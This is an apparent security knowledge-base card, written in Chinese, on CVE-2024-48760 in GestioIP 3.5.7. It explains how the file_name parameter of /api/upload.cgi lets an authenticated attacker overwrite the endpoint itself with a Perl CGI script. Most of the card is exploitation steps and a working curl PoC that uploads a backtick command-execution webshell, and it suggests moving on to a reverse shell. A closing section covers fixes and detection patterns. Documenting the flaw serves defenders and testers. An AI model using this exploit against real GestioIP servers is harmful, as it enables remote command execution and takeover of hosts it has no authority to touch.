---
id: web-generic-file-upload-gestioip-upload-cgi-filename-overwrite-webshell
title: GestioIP upload.cgi：file_name 参数决定落盘名，覆盖 CGI 自身为 Perl Webshell 执行命令
type: scenario
domain: web
path: web/generic/file-upload
technique: gestioip-upload-cgi-filename-overwrite-webshell
tags:
- gestioip
- cve-2024-48760
- file-upload
- cgi
- perl
- arbitrary-file-write
- webshell
- rce
cve:
- CVE-2024-48760
affected_versions: 3.5.7
severity: critical
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1089
  verified_at: '2026-12-12T21:02:33+08:00'
  notes: 已对照原文10图核对并修正：open实际使用相对$filename而非带var/data前缀的$file，写入CGI工作目录即/gestioip/api/，故file_name=upload.cgi可覆盖端点自身；CVE-2024-48760与版本3.5.7有原文标题及通告截图明确支持
url: /docs/web/generic/file-upload/web-generic-file-upload-gestioip-upload-cgi-filename-overwrite-webshell/
draft: false
kb_aliases:
- CVE-2024-48760
- GestioIP 任意文件上传
- upload.cgi 覆盖
- file_name 落盘名
- leases_file 上传流
- Perl CGI webshell
---

## 一句话结论

GestioIP 3.5.7 的 `/api/upload.cgi` 用表单参数 `file_name` 作为相对落盘路径（`open` 直接使用 `$filename`，相对 CGI 进程工作目录，即脚本所在的 `/api/` 目录）把 `leases_file` 上传流原样写入；文件名只限制为 `[A-Za-z0-9-_.]+`，而该目录同时 Web 可访问且允许 CGI 执行，攻击者只需 POST `file_name=upload.cgi` 并把 Perl 命令执行脚本作为内容上传，即可覆盖上传端点自身，访问 `/api/upload.cgi` 即执行任意命令。

## 原理

- **两个参数各司其职**：upload.cgi（Perl、CGI.pm）用 `$q->param("file_name")` 取“目标文件名”，用 `$q->upload('leases_file')` 取“上传内容流”；随后 `open(OUTFILE,'>',"$filename")` 以相对路径打开目标文件（源码中虽另有 `my $file = '/usr/share/gestioip/var/data/' . $filename`，但该 open 并未使用它），再循环 `read`/`print OUTFILE` 把上传内容写入。multipart 文件段自带的 `filename` 不参与落盘命名——真正决定路径的是独立的 `file_name` 字段。
- **三道前置校验**：`file_name` 必须匹配 `^[A-Za-z0-9-_.]+$`（不允许 `/`，因此不能目录穿越，但允许 `.cgi` 等扩展名）；`Content-Length ≤ 10MB`；`leases_file` 必须已定义。满足后即进入写文件逻辑。
- **相对路径落在 CGI 目录是根因**：open 使用未加前缀的 `$filename`，Apache 执行 CGI 时工作目录即脚本所在目录（如 `/usr/share/gestioip/api/`），文件实际写在 `/gestioip/api/` 下，且该目录启用 CGI 执行；因此写进去的 `.cgi` 会被 Apache 当脚本运行。先上传 `1.txt` 再访问 `/gestioip/api/1.txt` 可验证“写入即 Web 可读”（原文截图正是如此），随后把 `file_name` 设为 `upload.cgi`，即用“上传端点自身”作为覆盖目标，保证 URL 必然可访问，无需猜测落盘路径。
- **为什么能命令执行**：文件内容不做任何类型/内容校验，攻击者写入一段 Perl CGI 脚本（先输出 `Content-type`，再执行反引号命令如 `id`/`whoami`），访问被覆盖的 `/gestioip/api/upload.cgi` 时由 Web 服务器以 `www-data` 身份解释执行。原请求中文件段的 filename（如 `perlcmd.cgi`）只是 CVE 描述里的称呼，对落盘无影响。
- **成立条件**：受影响版本（3.5.7）+ 能访问上传端点（原文请求携带 `Authorization: Basic`，通常需要有效账号/HTTP Basic 凭据）+ CGI 所在目录可写、Web 可访问且启用 CGI；缺一不可。

## 触发条件

- 目标为 GestioIP 3.5.7（受影响版本），`/api/upload.cgi` 可达并已通过认证（原文带 Basic 认证头）。
- 知道或能拿到一个有效登录/HTTP Basic 凭据。
- CGI 脚本所在目录（如 `/gestioip/api/`，即相对落盘位置）对 Web 进程可写并开启 CGI/脚本执行。
- 上传体积不超过 10MB，`file_name` 只含字母、数字、`-_.`（不能带 `/`）。
- 攻击者能把生成的 CGI 文件名（如 `upload.cgi` 或目录内其他脚本名）与请求对应起来访问。

## 利用步骤

1. 确认上传端点与认证方式：`POST /gestioip/api/upload.cgi`，观察 401/200 判断是否需要 Basic 凭据。
2. 可写性/可读性测试：`file_name=1.txt`、`leases_file` 内容任意，上传成功后访问 `/gestioip/api/1.txt`，能读回内容说明落盘目录在 Web 路径下。
3. 准备 Perl CGI 脚本内容（输出 `Content-type` 后执行命令），作为 `leases_file` 的表单内容。
4. 覆盖上传端点：`file_name=upload.cgi`（文件段 filename 任意，如 `perlcmd.cgi`），上传成功返回 XML `OK`。
5. 访问 `/gestioip/api/upload.cgi` 触发执行，命令以 Web 服务器用户（如 `www-data`）身份运行；随后换成反弹 shell 或参数化 webshell 继续利用。
6. 若需保留原端点行为或目标路径不同，可先读源码确认 open 的实际目标（原文中 open 直接使用相对 `$filename` 而非 `$file`）与 CGI 工作目录。

## PoC

```bash
# 1) 可写性测试：写 1.txt 并确认 Web 可读
curl -s -u '<user>:<pass>' \
  -F 'file_name=1.txt' \
  -F 'leases_file=@/tmp/test.txt' \
  http://<target>/gestioip/api/upload.cgi
curl -s http://<target>/gestioip/api/1.txt

# 2) 覆盖 upload.cgi 为 Perl CGI 命令执行脚本
cat > /tmp/perlcmd.cgi <<'EOF'
#!/usr/bin/perl -w
print "Content-type: text/plain\n\n";
my @cmd = `id`;
foreach my $line (@cmd) { print $line; }
EOF
curl -s -u '<user>:<pass>' \
  -F 'file_name=upload.cgi' \
  -F 'leases_file=@/tmp/perlcmd.cgi;filename=perlcmd.cgi' \
  http://<target>/gestioip/api/upload.cgi

# 3) 访问被覆盖的 CGI 触发命令执行
curl -s http://<target>/gestioip/api/upload.cgi
```

## 变体与关联

- **同目录任意脚本名**：只要满足字符集，`file_name` 可写成目录内其他 `.cgi`/脚本名，覆盖后访问对应 URL 即可；原上传端点本身是最稳的覆盖目标。
- **独立参数决定落盘名的通用形态**：另一类“filePath/filename 参数不一致”的上传见 [[web-generic-file-upload-filename-filepath-parameter-mismatch]]；本卡的区别是落盘路径为相对路径、直接写入 CGI 目录，且可覆盖上传端点自身。
- **边界**：文件名不允许 `/`，无法写出目标目录；目录不可写、CGI 执行关闭或目录不在 Web 路径下时，上传成功也无法执行；若认证不可得，需先获取凭据。
- **关联**：Perl/CGI 参数解析与上传句柄的其他问题可参考 [[upload-filename-param-rename-cmdi]] 一类的多文件名参数场景（不同利用方向）。

## 检测与防御

- **修复**：不要让用户参数决定落盘文件名；服务端生成随机文件名、固定扩展名白名单（禁止 `.cgi/.pl/.htaccess` 等可执行/配置名）；数据目录移出 Web 根并关闭脚本执行（`Options -ExecCGI`/移除 Handler），上传内容做类型与内容校验。
- **权限**：Web 进程对上传目录只写不可执行；上传文件名与内容分离存储（随机名 + 元数据表记录原名）。
- **检测**：上传请求中 `file_name` 出现 `.cgi`/`.pl`/`.htaccess` 等敏感名；上传成功后紧跟对同一路径的访问；Web 目录出现新 CGI 或端点文件被修改（文件完整性监控/哈希基线）；`upload.cgi` 自身内容或 mtime 异常变化。
